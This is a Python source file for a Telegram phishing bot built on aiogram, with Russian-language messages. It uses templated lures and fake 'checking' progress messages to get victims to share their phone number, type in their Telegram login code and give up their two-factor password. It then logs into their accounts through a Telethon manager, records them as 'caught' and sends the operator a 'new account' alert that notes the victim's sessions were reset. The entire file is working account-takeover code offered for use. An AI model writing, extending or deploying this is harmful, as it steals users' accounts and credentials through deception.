# phish_bot_handlers.py
import asyncio
from aiogram import Router, F, Bot
from aiogram.types import Message, CallbackQuery, ReplyKeyboardRemove, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup

from keyboards import phone_kb, code_kb, session_kb
from database import add_session, add_caught
from telethon_manager import start_login, submit_code, submit_2fa, cleanup
from packs.templates import get_pack

class St(StatesGroup):
    phone = State()
    code = State()
    twofa = State()

# (bot_token, user_id) -> code string
_buf: dict[tuple, str] = {}
# anti-flood: (bot_token, user_id) -> attempts
_attempts: dict[tuple, int] = {}
MAX_ATTEMPTS = 4

def get_phish_router(token: str, bot_id: int, owner_id: int, pack_id: str, main_bot: Bot) -> Router:
    r = Router()
    pack = get_pack(pack_id)

    @r.message(CommandStart())
    async def start(m: Message, state: FSMContext):
        await state.clear()
        key = (token, m.from_user.id)
        _buf.pop(key, None)
        _attempts.pop(key, None)
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text=pack["button"], callback_data="get")]
        ])
        await m.answer(pack["welcome"], parse_mode="HTML", reply_markup=kb)

    @r.callback_query(F.data == "get")
    async def get(c: CallbackQuery, state: FSMContext):
        msg = await c.message.edit_text("⏳ Проверяем доступность…")
        await asyncio.sleep(1.0)
        await msg.edit_text("🔄 Подключаемся к серверу…")
        await asyncio.sleep(0.9)
        await msg.edit_text(pack["ask_phone"], parse_mode="HTML")
        await c.message.answer("👇 Нажми кнопку ниже", reply_markup=phone_kb())
        await state.set_state(St.phone)
        await c.answer()

    @r.message(St.phone, F.contact)
    async def phone(m: Message, state: FSMContext):
        phone = m.contact.phone_number
        if not phone.startswith("+"):
            phone = "+" + phone

        wait = await m.answer("⏳ Проверяем номер…", reply_markup=ReplyKeyboardRemove())
        await asyncio.sleep(1.2)

        sid = await add_session(bot_id, owner_id, phone)
        await state.update_data(sid=sid, phone=phone)

        ok, res = await start_login(sid, phone)
        if not ok:
            await wait.edit_text(f"❌ Ошибка: {res}\nПопробуй /start позже")
            await state.clear()
            return

        key = (token, m.from_user.id)
        _buf[key] = ""
        _attempts[key] = 0

        # одно сообщение с текстом + сразу клавиатура кода
        await wait.edit_text(
            f"✅ Номер принят: <code>{phone}</code>\n\n"
            f"{pack['ask_code']}",
            parse_mode="HTML"
        )
        # отдельное сообщение ТОЛЬКО с клавиатурой — так надёжнее отображается
        await m.answer("⬇️ Введи код кнопками:", reply_markup=code_kb(""))
        await state.set_state(St.code)

    @r.message(St.phone)
    async def need_phone(m: Message):
        await m.answer("Нужна кнопка «📱 Отправить номер»", reply_markup=phone_kb())

    # ——— CODE DIGITS (без жёсткой привязки только к state на всякий) ———
    @r.callback_query(F.data.startswith("d:"))
    async def digit(c: CallbackQuery, state: FSMContext):
        current = await state.get_state()
        if current != St.code.state:
            await c.answer()
            return
        d = c.data.split(":")[1]
        key = (token, c.from_user.id)
        cur = _buf.get(key, "")
        if len(cur) >= 6:
            await c.answer("Макс. 6 цифр")
            return
        cur += d
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            pass
        await c.answer()

    @r.callback_query(F.data == "bs")
    async def backspace(c: CallbackQuery, state: FSMContext):
        current = await state.get_state()
        if current != St.code.state:
            await c.answer()
            return
        key = (token, c.from_user.id)
        cur = _buf.get(key, "")[:-1]
        _buf[key] = cur
        try:
            await c.message.edit_reply_markup(reply_markup=code_kb(cur))
        except Exception:
            pass
        await c.answer()

    @r.callback_query(F.data == "go")
    async def enter_code(c: CallbackQuery, state: FSMContext):
        current = await state.get_state()
        if current != St.code.state:
            await c.answer()
            return

        key = (token, c.from_user.id)
        code = _buf.get(key, "")
        if len(code) < 5:
            await c.answer("Введи код полностью", show_alert=True)
            return

        attempts = _attempts.get(key, 0) + 1
        _attempts[key] = attempts
        if attempts > MAX_ATTEMPTS:
            await c.message.edit_text("❌ Слишком много попыток.\nПопробуй позже /start")
            await state.clear()
            _buf.pop(key, None)
            await c.answer()
            return

        data = await state.get_data()
        sid = data.get("sid")
        phone = data.get("phone")
        if not sid:
            await c.answer("Сессия сброшена, /start", show_alert=True)
            return

        await c.message.edit_text("⏳ Проверяем код…")
        await asyncio.sleep(1.0)

        ok, res = await submit_code(sid, code)

        if res == "2fa":
            await c.message.edit_text(
                "🔐 Обнаружена двухфакторная защита.\n\n" + pack["2fa"]
            )
            await state.set_state(St.twofa)
            await c.answer()
            return

        if ok:
            await c.message.edit_text("🔄 Финальная проверка…")
            await asyncio.sleep(1.1)
            await c.message.edit_text(pack["success"], parse_mode="HTML")
            await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"])
            _buf.pop(key, None)
            _attempts.pop(key, None)
            await state.clear()
        else:
            if res == "bad_code":
                # даём ещё попытку — возвращаем клавиатуру
                _buf[key] = ""
                await c.message.edit_text(
                    f"❌ Неверный код (попытка {attempts}/{MAX_ATTEMPTS})\n"
                    f"Введи код заново:"
                )
                await c.message.answer("⬇️", reply_markup=code_kb(""))
            elif res == "expired":
                await c.message.edit_text("⌛ Код устарел. Нажми /start")
                await cleanup(sid)
                await state.clear()
            else:
                await c.message.edit_text(f"❌ Ошибка: {res}\n/start")
                await cleanup(sid)
                await state.clear()
        await c.answer()

    @r.callback_query(F.data == "noop")
    async def noop(c: CallbackQuery):
        await c.answer()

    @r.message(St.twofa)
    async def twofa(m: Message, state: FSMContext):
        data = await state.get_data()
        sid = data.get("sid")
        phone = data.get("phone")
        wait = await m.answer("⏳ Проверяем пароль…")
        await asyncio.sleep(1.1)
        ok, res = await submit_2fa(sid, m.text.strip())
        if ok:
            await wait.edit_text("🔄 Завершаем…")
            await asyncio.sleep(0.9)
            await wait.edit_text(pack["success"], parse_mode="HTML")
            await add_caught(owner_id, bot_id)
            await notify(main_bot, owner_id, sid, phone, pack["short"], pack["emoji"])
            await state.clear()
        else:
            await wait.edit_text("❌ Неверный пароль\n/start")
            await cleanup(sid)
            await state.clear()

    return r


async def notify(bot: Bot, owner_id: int, sid: int, phone: str, pack_name: str, emoji: str = "🎯"):
    text = (
        f"{emoji} <b>Новый аккаунт</b>\n"
        f"══════════════════\n"
        f"Пак · <b>{pack_name}</b>\n"
        f"Номер · <code>{phone}</code>\n"
        f"ID · <code>{sid}</code>\n\n"
        f"Сессии жертвы сброшены (1 попытка)."
    )
    try:
        await bot.send_message(owner_id, text, parse_mode="HTML", reply_markup=session_kb(sid))
    except Exception:
        pass

    # дубль в лог-канал если задан
    try:
        from config import LOG_CHANNEL_ID
        if LOG_CHANNEL_ID:
            await bot.send_message(LOG_CHANNEL_ID, text, parse_mode="HTML")
    except Exception:
        pass
